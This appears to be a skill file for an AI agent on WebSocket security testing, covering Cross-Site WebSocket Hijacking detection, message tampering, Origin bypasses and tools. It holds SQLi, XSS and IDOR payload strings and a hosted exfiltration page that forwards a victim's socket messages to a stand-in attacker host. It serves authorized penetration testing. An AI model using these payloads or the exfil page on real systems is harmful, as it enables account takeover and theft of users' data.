---
name: web-sockets
description: "WebSocket security testing. Use when an app uses ws://wss:// — test message injection/authz, handshake tampering, and Cross-Site WebSocket Hijacking (CSWSH)."
metadata:
  user-invocable: "true"
---

# Web Sockets

## Shortcut
Intercept the WS traffic in Burp and treat each message like a request: tamper fields for SQLi/XSS/IDOR/authz. Check CSWSH first — if the handshake has no CSRF token and relies on cookies, an attacker page can open the victim's authenticated socket and read/exfiltrate data. Also tamper handshake headers (Origin, auth) for bypasses.

## Detection
- CSWSH: look at the `Upgrade` handshake — if there's no unpredictable token and auth is cookie-only, host a page that opens `new WebSocket('wss://target/...')` from another origin; if it connects and receives data, it's vulnerable.
- Check whether the server validates the `Origin` header on the handshake.
- False positives: a handshake carrying a per-session token/nonce, or a server that rejects foreign `Origin`, is not CSWSH. Confirm your off-origin socket actually connects and returns authed data.

## Payloads
Message tampering (in Burp/wsrepl): inject into JSON fields:
```
{"action":"getOrder","id":1001}   -> id:1002 (IDOR)
{"msg":"<img src=x onerror=alert(1)>"}  (stored XSS to other clients)
{"q":"' OR 1=1-- -"}  (SQLi over WS)
```
CSWSH exfil page (host off-origin):
```html
<script>
var ws=new WebSocket('wss://target/messages');
ws.onopen=()=>ws.send('{"action":"history"}');
ws.onmessage=e=>fetch('//attacker/?d='+btoa(e.data),{mode:'no-cors'});
</script>
```
Fuzz messages through an HTTP proxy harness so sqlmap/ffuf work:
```
python ws-harness.py -u "ws://t/endpoint" -m msg.txt   # [FUZZ] in msg.txt
```

## Bypasses
- Origin check present -> if it allows a subdomain you can XSS, run CSWSH from there. If it only checks substring, use `target.com.evil.com`.
- Auth in handshake header -> replay/steal via another bug; `Sec-WebSocket-Protocol` sometimes carries the token (pass as 2nd `WebSocket()` arg).

## Escalation & Impact
- CSWSH -> read the victim's real-time data / perform actions = ATO-grade. Message injection -> SQLi/XSS/IDOR with the usual impacts.
- Demonstrate by exfiltrating one authed message cross-origin, or by a successful injected action.

## Tools
- Burp (WebSockets history, repeater), [wsrepl](https://github.com/doyensec/wsrepl), [websocket-turbo-intruder](https://github.com/PortSwigger/websocket-turbo-intruder), [socketsleuth](https://github.com/snyk/socketsleuth).

## References
- https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Web%20Sockets
- https://portswigger.net/web-security/websockets
